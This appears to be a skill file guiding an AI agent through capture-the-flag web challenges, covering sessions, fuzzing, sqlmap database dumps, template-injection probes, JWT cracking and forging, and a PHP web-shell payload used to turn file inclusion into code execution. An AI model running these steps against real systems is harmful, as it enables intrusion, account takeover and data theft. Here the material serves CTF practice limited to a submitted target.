---
id: web-stateful-http-jwt
name: Stateful HTTP, JWT, and bundle-driven web recon
description: Keep cookies/auth across requests, fuzz endpoints, probe SQLi/SSTI, crack or forge JWTs, and mine JS bundles for hidden routes and secrets.
category: web
triggers: [http, cookie, session, jwt, bearer, login, api, ffuf, sqlmap, ssti, source map, javascript, lfi, php filter]
tools: []
requires: [target]
auto: true
trusted: true
priority: 97
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-bookstore-231e9a]
references: [skill:web-category-overview, skill:challenge-bookstore-231e9a]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
optional_tools: [http_session_start, http_request, http_parallel, web_fuzz, sqlmap_scan, ssti_probe, js_analyze, jwt_inspect, jwt_crack, jwt_forge, php_filter_chain, payload_library]
---
# Stateful HTTP, JWT, and bundle recon

Use this when the target is a web app, API, or SPA. Only test the submitted
target.

## 1. Open a session and map the app

```text
http_session_start(base_url="http://target", headers={...}, cookies={...})
http_request(session_id=..., path="/")
js_analyze(url="http://target/", fetch_scripts=true)
```

`js_analyze` returns endpoints, secret-like assignments, JWTs, source maps, and
flag candidates from the HTML and same-origin bundles. Fed a directory, it
scans every `.js` file.

## 2. Discover hidden paths and parameters

```text
web_fuzz(url="http://target/FUZZ", extensions=".php,.bak,.txt")
web_fuzz(url="http://target/api?file=FUZZ", filter_status="404")
```

Default wordlist is `/usr/share/wordlists/dirb/common.txt`. Filter by status,
size, or words. Use `http_parallel` for a small custom list when ffuf is not
appropriate.

## 3. Classify the injection

```text
sqlmap_scan(url="http://target/item?id=1", action="detect", level=2, risk=1)
sqlmap_scan(url=..., action="dbs")
sqlmap_scan(url=..., action="dump", db="app", table="users")
ssti_probe(url="http://target/", param="name")
```

`ssti_probe` sends arithmetic markers (`{{1337*1337}}`, `${...}`, `<%= ... %>`)
and then engine-specific `id` payloads. `sqlmap_scan` runs batch mode with
`--flush-session`; keep risk at 1 until the target is stable.

Look up bypasses with:

```text
payload_library(category="sqli")
payload_library(category="ssti")
payload_library(category="lfi")
payload_library(query="filter chain")
```

## 4. JWT work

```text
jwt_inspect(token=...)
jwt_crack(token=...)
jwt_forge(token=..., claims={"role":"admin"}, secret=..., algorithms=["HS256"])
```

Try `alg=none` (empty and stripped signature), weak HMAC secrets, `kid` path
traversal, `jku`/`jwk` injection, and RS256→HS256 key confusion when the public
key is available. `jwt_forge` returns all variants; test each one.

## 5. LFI to RCE

```text
php_filter_chain(code="<?php system($_GET['c']); ?>")
```

Put the returned `php://filter/...` string in an include/require parameter.
Unlike log poisoning or uploads, it needs no writable path. The chain is long;
if a WAF caps the parameter, fall back to `data://`, `php://input`, log
poisoning, or a `phar://` gadget.

## 6. Common web pivots

- Read source with `php://filter/convert.base64-encode/resource=index.php`.
- Use `payload_library(category="lfi")` for wrappers and log poisoning.
- Use `payload_library(category="ssrf")` for metadata endpoints and gopher.
- Use `listener_start` / `listener_events` for OOB callbacks, then
  `payload_library(category="cmdi")` or `xxe` for the payload.
- For a race, send the same request with `http_parallel` and compare balances
  or coupon counts.

## 7. Verify

Copy the exact flag shape from the challenge. A value reflected in a response
is a candidate until the platform or service accepts it.
